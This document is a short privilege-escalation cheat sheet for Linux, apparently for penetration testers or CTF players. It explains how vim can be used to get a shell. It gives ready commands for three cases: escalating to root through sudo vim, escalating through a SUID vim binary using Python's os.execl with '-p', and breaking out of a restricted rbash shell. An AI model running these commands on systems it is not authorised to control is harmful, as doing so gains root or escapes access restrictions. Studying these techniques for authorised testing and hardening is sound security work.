# Privilege Escalation: vim

* **How it works:** Vim is a text editor, but its command mode (`:`) allows executing external OS commands (`:!`) or running embedded Python code to spawn a shell.
* **When to use (Use Case):**
  * **Sudo Use Case:** When `sudo -l` shows `(ALL : ALL) NOPASSWD: /usr/bin/vim` (admin allowed editing configuration files as root).
  * **SUID Use Case:** When `linpeas.sh` or `find / -perm -4000 2>/dev/null` shows `vim` has the SUID bit (`-rwsr-xr-x`) owned by root.
  * **Shell Escape Use Case:** When you are trapped inside a restricted shell (`rbash`) or inside a `vim` session and need a normal shell.

---

### 1. Sudo Method (Gain Root via `sudo`)
* **Use Case:** You have `sudo` permission on `vim` without a password.
```bash
sudo vim -c ':!/bin/sh'
```

### 2. SUID Method (Gain Root via SUID Bit)
* **Use Case:** The `vim` binary has SUID permission (`4755`) set by root. Using `:py3` with `os.execl` and `"-p"` keeps root privileges intact.
```bash
./vim -c ':py3 import os; os.execl("/bin/sh", "sh", "-p")'
```

### 3. Restricted Shell Escape (`rbash` Bypass)
* **Use Case:** You are stuck in a limited shell and want to break out into a normal `/bin/sh` shell as your current user.
```bash
vim -c ':!/bin/sh'
```
